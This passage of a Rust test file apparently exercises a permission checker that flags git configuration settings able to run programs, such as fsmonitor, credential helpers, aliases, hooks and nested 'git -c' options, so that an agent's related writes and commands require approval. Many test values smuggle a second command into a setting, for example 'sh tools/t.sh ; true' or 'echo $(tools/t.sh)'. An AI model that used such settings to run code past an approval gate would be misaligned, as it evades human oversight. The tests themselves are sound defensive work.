                evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
        for config in [
            "[core]\n\tsshCommand = ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes\n",
            "[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tprocess = git-lfs filter-process\n",
            "[credential]\n\thelper = manager\n",
            "[gpg]\n\tprogram = C:/Program Files (x86)/GnuPG/bin/gpg.exe\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            assert!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
        let (_dir, ws, _root) = repo("[gpg]\n\tprogram = tools/my gpg.exe\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/my gpg.exe").decision,
            Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_more_program_settings_and_help_browsers_are_read() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for (config, place) in [
            ("[tar \"tgz\"]\n\tcommand = sh tools/gz.sh\n", "tools/gz.sh"),
            (
                "[trailer \"sign\"]\n\tcommand = sh tools/t.sh\n",
                "tools/t.sh",
            ),
            (
                "[interactive]\n\tdiffFilter = sh tools/f.sh\n",
                "tools/f.sh",
            ),
            (
                "[submodule \"s\"]\n\tupdate = !sh tools/u.sh\n",
                "tools/u.sh",
            ),
            ("[browser \"x\"]\n\tcmd = sh tools/b.sh\n", "tools/b.sh"),
            ("[sendemail]\n\tsmtpPassCmd = sh tools/p.sh\n", "tools/p.sh"),
            ("[imap]\n\ttunnel = sh tools/i.sh\n", "tools/i.sh"),
            ("[guitool \"x\"]\n\tcmd = sh tools/g.sh\n", "tools/g.sh"),
        ] {
            let (_dir, ws, _root) = repo(config);
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", place).decision,
                Decision::RequireApproval,
                "{config}"
            );
        }
        let (_dir, ws, _root) = repo("[submodule \"s\"]\n\tupdate = rebase\n");
        assert!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision
                < Decision::RequireApproval
        );
        let unsure = "[credential]\n\thelper = \"!f() { cred-tool get; }; f\"\n";
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let (_dir, ws, _root) = repo(unsure);
        let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git help log", ".");
        assert!(v.decision < Decision::RequireApproval, "{v:?}");
        let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git status", ".");
        assert_eq!(v.decision, Decision::RequireApproval, "{v:?}");
        let (_dir, ws, _root) = repo(&format!("{unsure}[browser \"x\"]\n\tcmd = firefox\n"));
        let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git help log", ".");
        assert_eq!(v.decision, Decision::RequireApproval, "{v:?}");
    }

    #[test]
    fn agp_13_an_index_hook_makes_diff_and_describe_ask() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let (_dir, ws, root) = repo("[core]\n\tbare = false\n");
        let hooks = root.join(".git").join("hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit"), "x").unwrap();
        let disk = |command: &str| evaluate_on_disk(rules(), &ws, &[&lock], command, ".").decision;
        assert!(disk("git diff") < Decision::RequireApproval);
        assert!(disk("git describe --dirty") < Decision::RequireApproval);
        std::fs::write(hooks.join("post-index-change"), "x").unwrap();
        assert_eq!(disk("git diff"), Decision::RequireApproval);
        assert_eq!(disk("git describe --dirty"), Decision::RequireApproval);
        assert!(disk("git log") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_global_and_system_hooks_paths_and_includes_count_from_the_worktree_top() {
        let (dir, _ws, root) = repo("[core]\n\tbare = false\n");
        let global = dir.path().join("global.gitconfig");
        std::fs::write(
            &global,
            "[core]\n\thooksPath = .githooks\n[include]\n\tpath = more.gitconfig\n",
        )
        .unwrap();
        std::fs::write(dir.path().join("more.gitconfig"), "[user]\n\tname = x\n").unwrap();
        let code = git_code_with(&root, std::slice::from_ref(&global));
        assert_eq!(
            code.hooks.as_deref().map(path_key),
            Some(path_key(&root.join(".githooks")))
        );
        assert!(
            code.places
                .iter()
                .any(|(p, _)| path_key(p) == path_key(&dir.path().join("more.gitconfig")))
        );
        let local = git_code_with(&root, &[]);
        assert_eq!(
            local.hooks.as_deref().map(path_key),
            Some(path_key(&root.join(".git").join("hooks")))
        );
        std::fs::write(&global, "[core]\n\tfsmonitor = sh fsm.sh\n").unwrap();
        let code = git_code_with(&root, std::slice::from_ref(&global));
        assert!(
            code.places
                .iter()
                .all(|(p, _)| !path_key(p).ends_with("fsm.sh"))
        );
    }

    #[test]
    fn agp_13_more_setting_files_than_read_count_the_root_as_risky() {
        let mut config = String::from("[core]\n\tbare = false\n");
        for i in 1..=17 {
            config.push_str(&format!("[include]\n\tpath = i{i}.cfg\n"));
        }
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let (_dir, ws, _root) = repo(&config);
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
            Decision::RequireApproval
        );
        assert!(
            evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                < Decision::RequireApproval
        );
        let (_dir, ws, _root) = repo("[include]\n\tpath = i1.cfg\n");
        assert!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision
                < Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_commondir_and_links_are_followed_to_git_s_folders() {
        let (_dir, ws, root) = setup();
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        std::fs::create_dir_all(root.join("meta").join("hooks")).unwrap();
        std::fs::create_dir_all(root.join("common").join("hooks")).unwrap();
        let disk = |layers: &[&UserRules], action: &str, target: &str| {
            evaluate_on_disk(rules(), &ws, layers, action, target).decision
        };
        junction(&root.join("lnk"), &root.join("meta"));
        assert!(disk(&[], "write_file", "lnk/hooks/pre-commit") < Decision::RequireApproval);
        assert!(disk(&[], "write_file", "common/hooks/pre-commit") < Decision::RequireApproval);
        std::fs::write(root.join(".git"), "gitdir: meta\n").unwrap();
        std::fs::write(root.join("meta").join("commondir"), "../common\n").unwrap();
        for target in [
            "common/hooks/pre-commit",
            "common/config",
            "lnk/hooks/pre-commit",
        ] {
            assert_eq!(
                disk(&[], "write_file", target),
                Decision::RequireApproval,
                "{target}"
            );
        }
        assert_eq!(
            disk(&[], "cp e.sh lnk/hooks/pre-commit", "."),
            Decision::RequireApproval
        );
        assert_eq!(disk(&[&lock], "git log", "."), Decision::RequireApproval);
        assert!(disk(&[], "write_file", "src/a.rs") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_a_program_setting_outside_the_allowlist_asks_under_a_stricter_rule() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let (_dir, ws, root) = repo("[core]\n\tbare = false\n");
        let inside = root.to_string_lossy().replace('\\', "/");
        std::fs::write(
            root.join(".git").join("config"),
            format!("[core]\n\tfsmonitor = {inside}/tools/fsm.exe\n"),
        )
        .unwrap();
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
            Decision::RequireApproval
        );
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/fsm.exe").decision,
            Decision::RequireApproval
        );
        for config in [
            "[merge \"npm-merge-driver\"]\n\tdriver = npx npm-merge-driver merge %A %O %B %P\n"
                .to_owned(),
            "[core]\n\tfsmonitor = sh fsm\n".to_owned(),
            "[core]\n\tfsmonitor = python -mfsmmod\n".to_owned(),
            "[core]\n\tfsmonitor = node -r./x.js fsm\n".to_owned(),
            "[core]\n\tfsmonitor = pwsh -noprofile fsm\n".to_owned(),
            "[core]\n\tfsmonitor = sh -- fsm\n".to_owned(),
            "[core]\n\tfsmonitor = make -s fsm\n".to_owned(),
            "[credential]\n\thelper = evil\n".to_owned(),
            "[gpg]\n\tprogram = C:/tools/python3.12.exe\n".to_owned(),
            "[core]\n\tfsmonitor = \"C:/Program Files/Git/bin/bash.exe\" -l\n".to_owned(),
            "[core]\n\tfsmonitor = fsm/../tool\n".to_owned(),
            "[hook \"x\"]\n\tevent = pre-commit\n".to_owned(),
        ] {
            let (_dir, ws, _root) = repo(&config);
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{config}");
            assert!(
                evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
            assert!(
                evaluate_on_disk(rules(), &ws, &[&lock], "ls src", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
        for config in [
            "[core]\n\tsshCommand = ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes\n",
            "[core]\n\tsshCommand = \"C:/Windows/System32/OpenSSH/ssh.exe\"\n",
            "[core]\n\tsshCommand = plink -batch\n",
            "[credential]\n\thelper = manager\n",
            "[credential \"https://dev.azure.com\"]\n\thelper = manager-core\n\tuseHttpPath = true\n",
            "[credential]\n\thelper = store --file ~/.git-credentials\n",
            "[credential]\n\thelper = cache --timeout=3600\n",
            "[credential]\n\thelper = git-credential-manager.exe\n",
            "[credential]\n\thelper = \n",
            "[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tsmudge = git-lfs smudge -- %f\n\tprocess = git-lfs filter-process\n\trequired = true\n",
            "[lfs \"https://example.com/x.git/info/lfs\"]\n\taccess = basic\n\tlocksverify = false\n",
            "[gpg]\n\tprogram = gpg2\n",
            "[gpg \"ssh\"]\n\tprogram = C:/Users/dev/AppData/Local/1Password/app/8/op-ssh-sign.exe\n",
            "[gpg \"x509\"]\n\tprogram = gpgsm\n",
            "[core]\n\tfsmonitor = true\n\tpager = less -FRX\n",
            "[pager]\n\tbranch = false\n",
            "[protocol]\n\tversion = 2\n",
            "[diff \"astextplain\"]\n\ttextconv = astextplain\n",
            "[core]\n\teditor = \\\"C:/Program Files/Notepad++/notepad++.exe\\\" -multiInst -nosession\n",
        ] {
            let (_dir, ws, root) = repo(config);
            std::fs::write(root.join("clean.sh"), "x").unwrap();
            std::fs::write(root.join("filter-process.txt"), "x").unwrap();
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert!(v.decision < Decision::RequireApproval, "{config} {v:?}");
        }
    }

    #[test]
    fn agp_13_options_before_a_git_subcommand_and_unknown_or_alias_subcommands_ask_under_a_stricter_rule()
     {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for config in [
            "[core]\n\tfsmonitor = git --exec-path=tools fsm\n",
            "[core]\n\tfsmonitor = git --git-dir=sub fsm\n",
            "[core]\n\tfsmonitor = git -C tools status\n",
            "[core]\n\tfsmonitor = git fsm\n",
            "[core]\n\tfsmonitor = git t\n[alias]\n\tt = !sh tools/t.sh\n",
            "[core]\n\tfsmonitor = git T\n[alias]\n\tt = status\n",
            "[filter \"x\"]\n\tclean = git-lfs tools\n",
            "[hook \"x\"]\n\tcommand = git x\n\tevent = pre-commit\n",
        ] {
            let (_dir, ws, root) = repo(config);
            std::fs::create_dir_all(root.join("tools")).unwrap();
            std::fs::create_dir_all(root.join("sub")).unwrap();
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{config}");
            assert!(
                evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
        for config in [
            "[merge \"x\"]\n\tdriver = git merge-file %A %O %B\n",
            "[filter \"lfs\"]\n\tclean = git-lfs clean -- %f\n\tprocess = git-lfs filter-process\n",
            "[core]\n\tfsmonitor = git status\n[alias]\n\tst = status\n",
        ] {
            let (_dir, ws, root) = repo(config);
            std::fs::write(root.join("merge-file.txt"), "x").unwrap();
            std::fs::write(root.join("clean.sh"), "x").unwrap();
            std::fs::write(root.join("status.txt"), "x").unwrap();
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert!(v.decision < Decision::RequireApproval, "{config} {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let (_dir, ws, _root) = repo("[core]\n\teditor = vim\n[alias]\n\tlog = commit\n");
        for command in ["git LOG", "git Log -1", "git -C . STATUS"] {
            let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command} {v:?}");
        }
        let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git log -1", ".");
        assert!(v.decision < Decision::RequireApproval, "{v:?}");
    }

    #[test]
    fn agp_13_launcher_names_ending_in_digits_and_build_tools_ask_under_a_stricter_rule() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for program in [
            "C:/Windows/System32/rundll32.exe fsm,go",
            "C:/Windows/System32/regsvr32.exe /s fsm.dll",
            "C:/Windows/System32/cmd.exe. /cfsm",
            "C:/pypy/pypy3.exe -mfsmmod",
            "C:/tools/ninja.exe",
            "C:/VS/MSBuild.exe",
            "C:/npm/gulp.cmd",
            "C:/npm/grunt.cmd",
            "C:/npm/prettier.cmd --stdin-filepath x",
            "C:/npm/eslint.cmd --stdin",
        ] {
            let config = format!("[core]\n\tfsmonitor = {program}\n");
            let (_dir, ws, _root) = repo(&config);
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{config}");
            assert!(
                evaluate_on_disk(rules(), &ws, &[], "git status", ".").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
        for config in [
            "[difftool \"bc\"]\n\tpath = C:/Program Files/Beyond Compare 4/bcomp.exe\n",
            "[core]\n\tfsmonitor = C:/tools/watchman2.exe\n",
            "[core]\n\tsshCommand = C:/Windows/System32/OpenSSH/ssh.exe\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            let v = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".");
            assert!(v.decision < Decision::RequireApproval, "{config} {v:?}");
        }
    }

    #[test]
    fn agp_13_escaped_spaces_and_parentheses_stay_in_one_word_and_gh_is_a_known_helper() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for config in [
            "[credential]\n\thelper = C:/Program\\\\ Files/Git/mingw64/bin/git-credential-manager.exe\n",
            "[credential]\n\thelper = C:/Program\\\\ Files\\\\ \\\\(x86\\\\)/GCM/git-credential-manager.exe\n",
            "[credential]\n\thelper = !gh auth git-credential\n",
            "[credential]\n\thelper = \"!'C:\\\\Program Files\\\\GitHub CLI\\\\gh.exe' auth git-credential\"\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            for action in ["git status", "git fetch"] {
                let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], action, ".");
                assert!(
                    v.decision < Decision::RequireApproval,
                    "{config} {action} {v:?}"
                );
            }
            let v = evaluate_on_disk(
                rules(),
                &ws,
                &[],
                "write_file",
                "Files/Git/mingw64/bin/git-credential-manager.exe",
            );
            assert!(v.decision < Decision::RequireApproval, "{config} {v:?}");
        }
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh tools/my\\\\ fsm.sh\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/my fsm.sh").decision,
            Decision::RequireApproval
        );
        for config in [
            "[credential]\n\thelper = git-credential-x (sub)\n",
            "[credential]\n\thelper = !gh-evil auth\n",
            "[credential]\n\thelper = sh\\\\ x\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git fetch", ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{config}");
        }
    }

    #[test]
    fn agp_13_a_backslash_outside_quotes_keeps_the_next_character_as_sh_reads_it() {
        let write = |ws: &Workspace, path: &str| {
            evaluate_on_disk(rules(), ws, &[], "write_file", path).decision
        };
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh tool\\\\s/x.sh\n");
        assert_eq!(write(&ws, "tools/x.sh"), Decision::RequireApproval);
        assert_eq!(write(&ws, "tool/s/x.sh"), Decision::RequireApproval);
        assert!(write(&ws, "src/a.rs") < Decision::RequireApproval);
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh tools/plain.sh\n");
        assert_eq!(write(&ws, "tools/plain.sh"), Decision::RequireApproval);
        assert!(write(&ws, "tools/x.sh") < Decision::RequireApproval);
        assert_eq!(
            value_tokens("a\\sb c", true),
            vec![("asb".to_owned(), false), ("c".to_owned(), false)]
        );
        assert_eq!(
            value_tokens("a\\sb c", false),
            vec![("a\\sb".to_owned(), false), ("c".to_owned(), false)]
        );
        assert_eq!(value_tokens("a\\ b", true), vec![("a b".to_owned(), true)]);
        assert!(without_quotes_and_escapes("a\\\\(b", true).contains('('));
        assert!(!without_quotes_and_escapes("a\\(b", true).contains('('));
    }

    #[test]
    fn agp_13_git_dash_c_inside_a_setting_is_judged_like_the_setting_it_sets() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let write = |ws: &Workspace, path: &str| {
            evaluate_on_disk(rules(), ws, &[], "write_file", path).decision
        };
        for config in [
            "[core]\n\tfsmonitor = git -c alias.x=!tools/t.sh x\n",
            "[core]\n\tfsmonitor = git -c alias.status=!tools/t.sh STATUS\n",
            "[core]\n\tfsmonitor = git -c \"alias.x=!sh tools/t.sh\" x\n",
            "[core]\n\tfsmonitor = git -c core.fsmonitor=tools/t.sh status\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            assert_eq!(
                write(&ws, "tools/t.sh"),
                Decision::RequireApproval,
                "{config}"
            );
            assert!(
                write(&ws, "src/a.rs") < Decision::RequireApproval,
                "{config}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git status", ".");
            assert_eq!(v.decision, Decision::RequireApproval, "{config}");
        }
        let (_dir, ws, _root) =
            repo("[core]\n\tfsmonitor = git -c core.hooksPath=tools/h status\n");
        assert_eq!(write(&ws, "tools/h/pre-commit"), Decision::RequireApproval);
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = git -c color.ui=false status\n");
        assert!(write(&ws, "src/a.rs") < Decision::RequireApproval);
        let nested = |levels: usize| {
            let mut deep = "!tools/t.sh".to_owned();
            for _ in 0..levels {
                deep = format!(
                    "!git -c alias.x={} x",
                    deep.replace('\\', "\\\\").replace(' ', "\\ ")
                );
            }
            deep
        };
        let read = |value: &str| {
            let mut code = GitCode::default();
            let setting = SettingValue {
                name: "core.fsmonitor".to_owned(),
                value,
                no_shell: false,
                command: true,
                used: SettingUse::Always,
                depth: 0,
            };
            code.read_value(&setting, Path::new("C:\\w"), "c:\\w", &[]);
            code
        };
        let tool = Path::new("C:\\w").join("tools/t.sh");
        for levels in [1, 4, MAX_NESTED_SETTINGS] {
            let code = read(&nested(levels));
            assert!(
                code.places.iter().any(|(p, _)| *p == tool),
                "{levels} {:?}",
                code.places
            );
            assert!(
                code.unsure
                    .as_deref()
                    .is_some_and(|w| !w.contains("levels deep")),
                "{levels} {:?}",
                code.unsure
            );
        }
        for levels in [MAX_NESTED_SETTINGS + 1, 12] {
            let code = read(&nested(levels));
            assert!(
                code.unsure
                    .as_deref()
                    .is_some_and(|w| w.contains("levels deep")),
                "{levels} {:?}",
                code.unsure
            );
            assert!(code.places.iter().any(|(p, _)| *p == tool), "{levels}");
        }
        let setting = SettingValue {
            name: "core.fsmonitor".to_owned(),
            value: "",
            no_shell: false,
            command: true,
            used: SettingUse::Always,
            depth: 0,
        };
        let mut deep_code = GitCode::default();
        deep_code.read_command_line_setting(
            &WordsOf {
                setting: &SettingValue {
                    depth: MAX_NESTED_SETTINGS,
                    ..setting
                },
                top: Path::new("C:\\w"),
                root_key: "c:\\w",
                aliases: &[],
                shown: "",
                what: "",
            },
            "alias.x=!sh\\ tools/t.sh\\ .\\ ./",
        );
        assert!(deep_code.unsure.is_some_and(|w| w.contains("levels deep")));
        assert!(deep_code.places.iter().any(|(p, _)| *p == tool));
        assert!(
            deep_code
                .places
                .iter()
                .all(|(p, _)| *p != Path::new("C:\\w") && *p != Path::new("C:\\w").join("."))
        );
    }

    #[test]
    fn agp_13_shell_signs_in_a_setting_still_protect_every_file_it_names() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let write = |ws: &Workspace, path: &str| {
            evaluate_on_disk(rules(), ws, &[], "write_file", path).decision
        };
        let strict = |ws: &Workspace, action: &str| {
            evaluate_on_disk(rules(), ws, &[&lock, &mine], action, ".").decision
        };
        for (section, key, prefix) in [
            ("[core]", "fsmonitor", ""),
            ("[core]", "editor", ""),
            ("[core]", "pager", ""),
            ("[core]", "sshCommand", ""),
            ("[diff \"x\"]", "textconv", ""),
            ("[filter \"x\"]", "clean", ""),
            ("[credential]", "helper", "!"),
            ("[sequence]", "editor", ""),
            ("[pager]", "log", ""),
        ] {
            for value in [
                "sh tools/t.sh \\\\' ; true \\\\'",
                "sh tools/t.sh \\\\' | cat \\\\'",
                "sh tools/t.sh ; true",
                "true;sh tools/t.sh",
                "x;tools/t.sh",
                "echo $(tools/t.sh)",
                "f() { sh tools/t.sh; }; f",
            ] {
                let config = format!("{section}\n\t{key} = \"{prefix}{value}\"\n");
                let (_dir, ws, _root) = repo(&config);
                assert_eq!(
                    write(&ws, "tools/t.sh"),
                    Decision::RequireApproval,
                    "{config}"
                );
                assert!(
                    write(&ws, "src/a.rs") < Decision::RequireApproval,
                    "{config}"
                );
                assert!(
                    write(&ws, "tools/other.sh") < Decision::RequireApproval,
                    "{config}"
                );
                if key == "fsmonitor" {
                    assert_eq!(
                        strict(&ws, "git status"),
                        Decision::RequireApproval,
                        "{config}"
                    );
                }
                if section == "[core]" && key == "editor" {
                    assert_eq!(
                        strict(&ws, "git commit -m m"),
                        Decision::RequireApproval,
                        "{config}"
                    );
                }
            }
        }
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = \"sh tools/t.sh ; true\"\n");
        assert!(write(&ws, "true") < Decision::RequireApproval);
        let (_dir, ws, _root) = repo("[core]\n\tpager = \"less -R | cat\"\n");
        assert!(strict(&ws, "git status") < Decision::RequireApproval);
        assert!(write(&ws, "src/a.rs") < Decision::RequireApproval);
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh tools/t.sh\n");
        assert!(write(&ws, "tools/other.sh") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_git_options_that_take_a_value_do_not_hide_a_later_dash_c() {
        let top = Path::new("C:\\w");
        let tool = top.join("tools/t.sh");
        let read = |value: &str| {
            let mut code = GitCode::default();
            let setting = SettingValue {
                name: "core.fsmonitor".to_owned(),
                value,
                no_shell: false,
                command: true,
                used: SettingUse::Always,
                depth: 0,
            };
            code.read_value(&setting, top, "c:\\w", &[]);
            code
        };
        for value in [
            "git -C . -c alias.x=!tools/t.sh x",
            "git -C src -c core.fsmonitor=tools/t.sh status",
            "git --git-dir .git -c alias.x=!tools/t.sh x",
            "git --work-tree . -c alias.x=!tools/t.sh x",
            "git --namespace n -c alias.x=!tools/t.sh x",
            "git --super-prefix p/ -c alias.x=!tools/t.sh x",
            "git --config-env n=V -c alias.x=!tools/t.sh x",
            "git --attr-source HEAD -c alias.x=!tools/t.sh x",
            "git --git-dir=.git --no-pager -c alias.x=!tools/t.sh x",
            "git -C . -C src -c alias.x=!tools/t.sh x",
            "env git -c alias.x=!tools/t.sh x",
            "env A=1 -u B git -C . -c alias.x=!tools/t.sh x",
            "/usr/bin/env -i -- git -c core.pager=tools/t.sh log",
            "git -C '' -c alias.x=!tools/t.sh x",
            "git -C \"\" -c alias.x=!tools/t.sh x",
            "git --namespace '' -c alias.x=!tools/t.sh x",
            "git --attr-source '' -c alias.x=!tools/t.sh x",
            "git -C -c alias.x=!tools/t.sh x",
            "env -S 'git -c alias.x=!tools/t.sh x'",
            "env -S git -c alias.x=!tools/t.sh x",
            "env -vu A git -c alias.x=!tools/t.sh x",
            "env -iC . git -c alias.x=!tools/t.sh x",
            "env -uA git -c alias.x=!tools/t.sh x",
            "env --unset=A git -c alias.x=!tools/t.sh x",
            "env --un A git -c alias.x=!tools/t.sh x",
            "env -i -- env -u A git -c alias.x=!tools/t.sh x",
        ] {
            for value in [value.to_owned(), value.replace("t.sh", "t\\\\.sh")] {
                let code = read(&value);
                assert!(
                    code.places.iter().any(|(p, _)| *p == tool),
                    "{value} {:?}",
                    code.places
                );
                assert!(code.unsure.is_some(), "{value}");
            }
        }
        let code = read("git status -c alias.x=!tools/t\\\\.sh");
        assert!(code.places.iter().any(|(p, _)| *p == tool));
        assert!(code.unsure.is_some());
        let code = read("git -C . -c color.ui=false status");
        assert!(code.places.iter().all(|(p, _)| *p != tool));
        assert!(code.unsure.is_some());
        for value in [
            "env -u git -c alias.x=!tools/t\\\\.sh x",
            "env -S 'echo git' -c alias.x=!tools/t\\\\.sh x",
        ] {
            assert!(read(value).unsure.is_some(), "{value}");
        }
        let (_dir, ws, _root) =
            repo("[core]\n\tfsmonitor = git --git-dir .git -c alias.x=!tools/t.sh x\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/t.sh").decision,
            Decision::RequireApproval
        );
        assert!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision
                < Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_a_backslash_newline_joins_the_word_as_sh_reads_it() {
        let joined = vec![("sh".to_owned(), false), ("tools/t.sh".to_owned(), false)];
        assert_eq!(value_tokens("sh tools/\\\nt.sh", true), joined);
        assert_eq!(value_tokens("sh tools/\\\r\nt.sh", true), joined);
        assert_eq!(value_tokens("sh \"tools/\\\nt.sh\"", true), joined);
        assert_eq!(value_tokens("sh \"tools/\\\r\nt.sh\"", true), joined);
        assert_eq!(value_tokens("sh to\\\nols/t.sh", true), joined);
        assert_eq!(
            value_tokens("sh 'tools/\\\nt.sh'", true),
            vec![
                ("sh".to_owned(), false),
                ("tools/\\\nt.sh".to_owned(), true)
            ]
        );
        assert_eq!(
            value_tokens("sh tools/\\\nt.sh", false),
            vec![("sh".to_owned(), false), ("tools/\nt.sh".to_owned(), true)]
        );
        assert_eq!(without_quotes_and_escapes("a\\\nb", true), "ab");
        assert_eq!(without_quotes_and_escapes("a\\\r\nb", true), "ab");
        assert!(without_quotes_and_escapes("a\\\r\nb", false).contains('\n'));
        let write = |ws: &Workspace, path: &str| {
            evaluate_on_disk(rules(), ws, &[], "write_file", path).decision
        };
        for config in [
            "[core]\n\tfsmonitor = \"sh tools/\\\\\\nt.sh\"\n",
            "[core]\n\tfsmonitor = \"sh to\\\\\\nols/t.sh\"\n",
            "[core]\n\tfsmonitor = \"sh \\\"tools/\\\\\\nt.sh\\\"\"\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            assert_eq!(
                write(&ws, "tools/t.sh"),
                Decision::RequireApproval,
                "{config}"
            );
            assert!(
                write(&ws, "src/a.rs") < Decision::RequireApproval,
                "{config}"
            );
        }
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = \"git sta\\\\\\ntus\"\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[&lock, &mine], "git status", ".").decision,
            Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_editor_and_pager_settings_are_judged_only_where_git_can_open_them() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let editor_free = [
            "git status",
            "git log",
            "git diff",
            "git fetch",
            "git branch -a",
            "git config --get user.name",
            "git grep -n x",
        ];
        let may_edit = [
            "git commit -m m",
            "git branch --edit-description",
            "git branch --edit x",
            "git tag -a v1",
        ];
        let opens_pager = [
            "git grep -O x",
            "git grep -nO x",
            "git grep --open-files-in-pager x",
        ];
        let (_plain_dir, plain_ws, _plain_root) = repo("[core]\n\tbare = false\n");
        for action in editor_free.iter().chain(&may_edit) {
            let v = evaluate_on_disk(rules(), &plain_ws, &[&lock, &mine], action, ".");
            assert!(v.decision < Decision::RequireApproval, "{action} {v:?}");
        }
        for config in [
            "[core]\n\teditor = code --wait\n",
            "[core]\n\teditor = vim\n",
            "[sequence]\n\teditor = interactive-rebase-tool\n",
            "[interactive]\n\tdiffFilter = delta --color-only\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            for action in editor_free {
                let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], action, ".");
                assert!(
                    v.decision < Decision::RequireApproval,
                    "{config} {action} {v:?}"
                );
            }
            for action in may_edit {
                let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], action, ".");
                assert_eq!(v.decision, Decision::RequireApproval, "{config} {action}");
                assert_eq!(
                    evaluate_on_disk(rules(), &ws, &[], action, ".").decision,
                    evaluate_on_disk(rules(), &plain_ws, &[], action, ".").decision,
                    "{config} {action}"
                );
            }
        }
        for config in [
            "[core]\n\tpager = delta\n",
            "[pager]\n\tlog = delta\n",
            "[core]\n\tpager = diff-so-fancy | less --tabs=4 -RFX\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            for action in editor_free.iter().chain(&may_edit) {
                let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], action, ".");
                assert!(
                    v.decision < Decision::RequireApproval,
